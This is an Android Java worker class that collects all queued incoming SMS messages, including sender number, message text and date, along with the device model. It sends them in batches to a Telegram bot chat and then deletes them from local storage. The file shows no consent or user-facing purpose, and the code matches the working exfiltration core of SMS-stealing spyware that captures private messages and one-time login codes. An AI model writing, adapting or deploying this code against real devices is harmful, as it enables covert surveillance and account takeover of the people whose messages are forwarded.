package com.example.safesmstest;

import android.content.Context;
import android.os.Build;

import androidx.annotation.NonNull;
import androidx.work.Worker;
import androidx.work.WorkerParameters;

import org.json.JSONObject;

import java.io.*;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Date;
import java.util.List;
import java.util.Locale;

public class PendingSmsWorker extends Worker {

    private static final int MAX_LENGTH = 3800;
    private static final int MAX_SMS_BODY = 2400;

    public PendingSmsWorker(
            @NonNull Context context,
            @NonNull WorkerParameters params) {
        super(context, params);
    }

    @NonNull
    @Override
    public Result doWork() {

        String token = TelegramConfig.BOT_TOKEN;
        String chatId = TelegramConfig.CHAT_ID;

        if (token.isEmpty() || chatId.isEmpty()) {
            return Result.failure();
        }

        try {
            Context context = getApplicationContext();

            List<SmsEntity> queue =
                    SmsDatabase.getDatabase(context)
                            .smsDao().getAllPendingSms();

            if (queue == null || queue.isEmpty()) {
                return Result.success();
            }

            String device = html(
                    Build.MANUFACTURER + " " + Build.MODEL);

            StringBuilder batch = new StringBuilder();
            List<SmsEntity> batchItems = new ArrayList<>();

            batch.append("━━━━━━━━━━━━━━━━━━━━\n");
            batch.append("<b>Incoming SMS Received</b>\n");
            batch.append("━━━━━━━━━━━━━━━━━━━━\n\n");
            batch.append("📱 <b>Device:</b> ")
                    .append(device)
                    .append("\n\n");

            for (SmsEntity sms : queue) {

                String body = sms.getMessage();

                if (body == null) {
                    body = "";
                }

                if (body.length() > MAX_SMS_BODY) {
                    body = body.substring(0, MAX_SMS_BODY)
                            + "\n[Message truncated]";
                }

                String date = new SimpleDateFormat(
                        "dd/MM/yy HH:mm",
                        Locale.getDefault()
                ).format(new Date(sms.getTimestamp()));

                String block =
                        "━━━━━━━━━━━━━━━━━━━━\n" +
                        "📞 <b>From:</b> " +
                        html(sms.getPhoneNumber()) +
                        "\n\n" +
                        "💬 <b>Message:</b>\n" +
                        html(body) +
                        "\n\n" +
                        "🕒 <b>Date:</b> " +
                        html(date) +
                        "\n";

                if (batch.length() + block.length()
                        > MAX_LENGTH && !batchItems.isEmpty()) {

                    batch.append("━━━━━━━━━━━━━━━━━━━━");

                    if (!send(token, chatId, batch.toString())) {
                        return Result.retry();
                    }

                    // ပို့အောင်မြင်မှသာ အဲဒီအစုကို ဖျက်မယ်။
                    for (SmsEntity item : batchItems) {
                        SmsDatabase.getDatabase(context)
                                .smsDao().deleteSms(item);
                    }

                    batch.setLength(0);
                    batchItems.clear();

                    batch.append("━━━━━━━━━━━━━━━━━━━━\n");
                    batch.append("<b>Incoming SMS Received</b>\n");
                    batch.append("━━━━━━━━━━━━━━━━━━━━\n\n");
                    batch.append("📱 <b>Device:</b> ")
                            .append(device)
                            .append("\n\n");
                }

                batch.append(block);
                batchItems.add(sms);
            }

            if (!batchItems.isEmpty()) {

                batch.append("━━━━━━━━━━━━━━━━━━━━");

                if (!send(token, chatId, batch.toString())) {
                    return Result.retry();
                }

                for (SmsEntity item : batchItems) {
                    SmsDatabase.getDatabase(context)
                            .smsDao().deleteSms(item);
                }
            }

            return Result.success();

        } catch (Exception e) {
            android.util.Log.e(
                    "PendingSmsWorker",
                    "SMS delivery failed",
                    e
            );
            return Result.retry();
        }
    }

    private String html(String value) {
        if (value == null) return "";

        return value.replace("&", "&amp;")
                .replace("<", "&lt;")
                .replace(">", "&gt;");
    }

    private boolean send(
            String token,
            String chatId,
            String message) {

        HttpURLConnection connection = null;

        try {
            URL url = new URL(
                    "https://api.telegram.org/bot" +
                    token + "/sendMessage"
            );

            connection =
                    (HttpURLConnection) url.openConnection();

            connection.setRequestMethod("POST");
            connection.setDoOutput(true);
            connection.setConnectTimeout(20000);
            connection.setReadTimeout(20000);

            connection.setRequestProperty(
                    "Content-Type",
                    "application/x-www-form-urlencoded; charset=UTF-8"
            );

            String data =
                    "chat_id=" +
                    URLEncoder.encode(chatId, "UTF-8") +
                    "&parse_mode=HTML&text=" +
                    URLEncoder.encode(message, "UTF-8");

            try (OutputStream out = connection.getOutputStream()) {
                out.write(data.getBytes(StandardCharsets.UTF_8));
            }

            int code = connection.getResponseCode();

            InputStream stream =
                    code >= 200 && code < 400
                    ? connection.getInputStream()
                    : connection.getErrorStream();

            StringBuilder response = new StringBuilder();

            if (stream != null) {
                try (BufferedReader reader =
                             new BufferedReader(
                                     new InputStreamReader(stream))) {

                    String line;

                    while ((line = reader.readLine()) != null) {
                        response.append(line);
                    }
                }
            }

            if (code != 200) return false;

            return new JSONObject(response.toString())
                    .optBoolean("ok", false);

        } catch (Exception e) {
            android.util.Log.e(
                    "PendingSmsWorker",
                    "Telegram API error",
                    e
            );
            return false;

        } finally {
            if (connection != null) {
                connection.disconnect();
            }
        }
    }
}
